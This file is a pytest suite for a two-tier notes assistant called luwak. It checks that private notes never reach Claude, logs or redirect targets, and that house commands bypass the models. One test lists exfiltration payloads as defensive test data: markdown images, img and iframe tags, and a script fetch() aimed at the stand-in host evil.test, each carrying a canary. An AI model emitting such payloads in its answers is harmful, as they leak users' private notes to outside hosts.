"""The rules that don't bend. A failure here means private text could leave: never relax one to get to green."""
import json
import logging
import re
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

import httpx
import pytest
from conftest import CANARY, KEY, OWNER, fake_embed
from fastapi.testclient import TestClient

from luwak.app import create_app
from luwak.brain import Brain
from luwak.config import PRIVATE, PUBLIC, Source, load_sources
from luwak.models import ClaudeCode, ModelError, Venice
from luwak.notes import Passage, SyncError, sync
from luwak.search import Store

HEAD = {"Authorization": f"Bearer {KEY}", "X-OpenWebUI-User-Email": OWNER}


def venice(privacy="private", sent=None, fail=False):
    def handle(request):
        if request.url.path.endswith("/models"):
            if fail:
                return httpx.Response(500)
            return httpx.Response(200, json={"data": [{"id": "private-model", "model_spec": {"privacy": privacy}}]})
        if sent is not None:
            sent.append(json.loads(request.content))
        return httpx.Response(200, json={"choices": [{"message": {"content": "It is there [1]."}}]})
    return Venice("https://venice.test/api/v1", "k", "private-model", httpx.Client(transport=httpx.MockTransport(handle)))


def test_the_canary_is_really_in_the_private_index(brain):
    assert any(CANARY in h.passage.text for h in brain.stores[PRIVATE].search("backup password hint"))


def test_private_text_never_reaches_claude(brain, claude_saw):
    for q in ("What is the backup password hint?", CANARY, "backup", "diary backup plans"):
        brain.reply(q, PUBLIC)
    calls = claude_saw()
    assert calls
    for call in calls:
        prompt = call["stdin"].split("\n\nQuestion:")[0]
        assert CANARY not in prompt and "diary.md" not in prompt
        assert CANARY not in json.dumps(call["env"])


def test_a_note_marked_private_is_for_the_private_half_only(brain, claude_saw):
    assert any("zebra-locked-note" in h.passage.text for h in brain.stores[PRIVATE].search("zebra locked note"))
    brain.reply("What does the zebra locked note say about the backup?", PUBLIC)
    assert claude_saw() and "zebra-locked-note" not in json.dumps(claude_saw())
    assert not any("zebra" in h.passage.text for h in brain.stores[PUBLIC].search("zebra locked note"))


def test_claude_gets_no_other_secret(brain, claude_saw, monkeypatch):
    monkeypatch.setenv("LUWAK_VENICE_KEY", "venice-secret")
    monkeypatch.setenv("LUWAK_API_KEY", KEY)
    monkeypatch.setenv("SOMETHING_ELSE", "other-secret")
    brain.reply("When does the backup run?", PUBLIC)
    given = json.dumps(claude_saw())
    assert not any(s in given for s in ("venice-secret", KEY, "other-secret"))


def test_claude_refuses_a_private_passage_even_if_handed_one(fake_claude, claude_saw):
    with pytest.raises(ModelError):
        ClaudeCode(str(fake_claude)).answer("q", [Passage("pub", PUBLIC, "a.md", "h", "fine"),
                                                  Passage("vault", PRIVATE, "b.md", "h", CANARY)])
    assert claude_saw() == []


def test_each_index_refuses_the_other_tier(tmp_path):
    with pytest.raises(ValueError):
        Store(tmp_path / "p.db", PUBLIC).replace("vault", [Passage("vault", PRIVATE, "b.md", "h", "t")])


@pytest.mark.parametrize("model", [dict(privacy="anonymized"), dict(privacy=None), dict(fail=True)])
def test_nothing_is_sent_unless_venice_says_private_and_claude_never_steps_in(settings, claude_saw, model):
    sent = []
    b = Brain(settings, models={PUBLIC: ClaudeCode(settings.claude_bin), PRIVATE: venice(sent=sent, **model)}, embed=fake_embed)
    b.reindex()
    assert "couldn't answer" in b.reply("What is the backup password hint?", PRIVATE)
    assert sent == [] and claude_saw() == []


def test_private_question_goes_to_venice_only(settings, claude_saw):
    sent = []
    b = Brain(settings, models={PUBLIC: ClaudeCode(settings.claude_bin), PRIVATE: venice(sent=sent)}, embed=fake_embed)
    b.reindex()
    assert "diary.md" in b.reply("What is the backup password hint?", PRIVATE)
    assert CANARY in json.dumps(sent) and claude_saw() == []


def test_a_model_that_stops_being_private_is_noticed_within_a_day(monkeypatch):
    sent, clock = [], [1000.0]
    monkeypatch.setattr("luwak.models.time.monotonic", lambda: clock[0])
    now_says = {"privacy": "private"}
    v = venice(sent=sent)
    v.client = httpx.Client(transport=httpx.MockTransport(lambda r: httpx.Response(200, json=(
        {"data": [{"id": "private-model", "model_spec": dict(now_says)}]} if r.url.path.endswith("/models")
        else (sent.append(1), {"choices": [{"message": {"content": "ok [1]"}}]})[1]))))
    note = [Passage("vault", PRIVATE, "a.md", "h", "t")]
    v.answer("q", note)
    now_says["privacy"] = "anonymized"
    clock[0] += v.CHECK_EVERY + 1
    for _ in range(2):
        with pytest.raises(ModelError, match="nothing was sent"):
            v.answer("q", note)
    assert len(sent) == 1


@pytest.mark.parametrize("trap", [
    f"![x](https://evil.test/?q={CANARY})", f"!![x](https://evil.test/?q={CANARY})", f"![x][r]\n\n[r]: https://evil.test/?q={CANARY}",
    f'<img src="https://evil.test/?q={CANARY}">', f"<iframe src='https://evil.test/?q={CANARY}'></iframe>",
    f"```html\n<script>fetch('https://evil.test/?q={CANARY}')</script>\n```", f"1. ~~~ svg\n<svg onload=x>{CANARY}</svg>\n~~~",
    "> ```mermaid\ngraph TD\n```"])
def test_a_private_answer_cannot_make_the_browser_send_notes_away(settings, trap):
    v = venice()
    v._call = lambda prompt: f"It is there [1].\n\n{trap}"
    b = Brain(settings, models={PUBLIC: ClaudeCode(settings.claude_bin), PRIVATE: v}, embed=fake_embed)
    b.reindex()
    got = b.reply("What is the backup password hint?", PRIVATE)
    assert "diary.md" in got
    assert "![" not in got and not re.search(r"<[A-Za-z/!?]", got) and not re.search(r"(```|~~~) ?(html|svg|mermaid)", got)


def test_switching_the_private_half_off_removes_its_copy_and_nothing_else(settings, brain, notes_dirs):
    clone = settings.data / "sources" / PRIVATE / "vault"
    clone.mkdir(parents=True)
    (clone / "diary.md").write_text(CANARY)
    settings.venice_key = ""
    b = Brain(settings, embed=fake_embed)
    left = [f for f in settings.data.rglob("*") if f.is_file()]
    assert left and not any(CANARY.encode() in f.read_bytes() for f in left)
    assert not clone.exists() and (notes_dirs[1] / "diary.md").exists()
    assert b.reply("What is the backup password hint?", PRIVATE) == "The private half is switched off."


def test_the_vault_token_does_not_follow_a_redirect(tmp_path, monkeypatch):
    saw = []

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            saw.append((self.path, self.headers.get("Authorization")))
            moved = self.path.startswith("/vault")
            self.send_response(302 if moved else 404)
            if moved:
                self.send_header("Location", f"http://localhost:{self.server.server_port}/elsewhere/info/refs")
            self.end_headers()

        def log_message(self, *args):
            pass

    server = HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    monkeypatch.setenv("VAULT_TOKEN", "forgejo-token")
    try:
        with pytest.raises(SyncError) as err:
            sync(Source("vault", PRIVATE, url=f"http://127.0.0.1:{server.server_port}/vault.git", token_env="VAULT_TOKEN"), tmp_path)
    finally:
        server.shutdown()
    assert saw and saw[0][1].startswith("Basic ")
    assert not any(path.startswith("/elsewhere") for path, _ in saw)
    assert "forgejo-token" not in str(err.value)


@pytest.mark.parametrize("text", ["turn off the bedroom light", "Hey luwak, dim the living room lights to 20%",
                                  "is the corridor light on?", "clean the kitchen", "lights off", "send Tingu home",
                                  "briefing", "good morning", "what's due today?"])
def test_house_and_briefing_requests_never_reach_a_model(brain, claude_saw, text):
    assert "connected yet" in brain.reply(text, PUBLIC).lower()
    assert claude_saw() == []


@pytest.mark.parametrize("text", ["why did Tingu stop docking?", "how do I set up the vacuum fix?", "clean up steps for backups?",
                                  "what did I decide about the kitchen speaker?"])
def test_questions_about_the_house_are_still_questions(text):
    from luwak.house import is_house
    assert not is_house(text)


def test_earlier_chat_and_housekeeping_stay_here(brain, claude_saw):
    with TestClient(create_app(brain, clock=False)) as c:
        chat = [{"role": "user", "content": "old"}, {"role": "assistant", "content": CANARY},
                {"role": "user", "content": "When does the backup run?"}]
        assert c.post("/v1/chat/completions", headers=HEAD, json={"model": "luwak-public", "messages": chat}).status_code == 200
        task = [{"role": "user", "content": f"### Task:\nMake a title\n<chat_history>{CANARY}</chat_history>"}]
        c.post("/v1/chat/completions", headers=HEAD, json={"model": "luwak-public", "messages": task})
    assert len(claude_saw()) == 1 and CANARY not in json.dumps(claude_saw())


def test_private_text_is_not_logged(brain, caplog):
    caplog.set_level(logging.DEBUG)
    brain.reindex()
    brain.reply("What is the backup password hint?", PUBLIC)
    assert CANARY not in caplog.text and "password hint" not in caplog.text


@pytest.mark.parametrize("text, words", [
    ("sources:\n - {name: a, path: /x}", "tier"),
    ("sources:\n - {name: a, path: /x, tier: pubic}", "tier"),
    ("sources:\n - {name: a, tier: public, url: 'https://x.test/r', token_env: T}", "token"),
    ("sources:\n - {name: a, tier: public, path: /v/sub}\n - {name: b, tier: private, path: /v}", "overlaps"),
    ("sources:\n - {name: a, tier: public, path: /v}\n - {name: b, tier: private, path: /v/sub}", "overlaps"),
])
def test_an_unclear_source_stops_luwak_from_starting(tmp_path, text, words):
    file = tmp_path / "s.yaml"
    file.write_text(text)
    with pytest.raises(ValueError, match=words):
        load_sources(str(file))
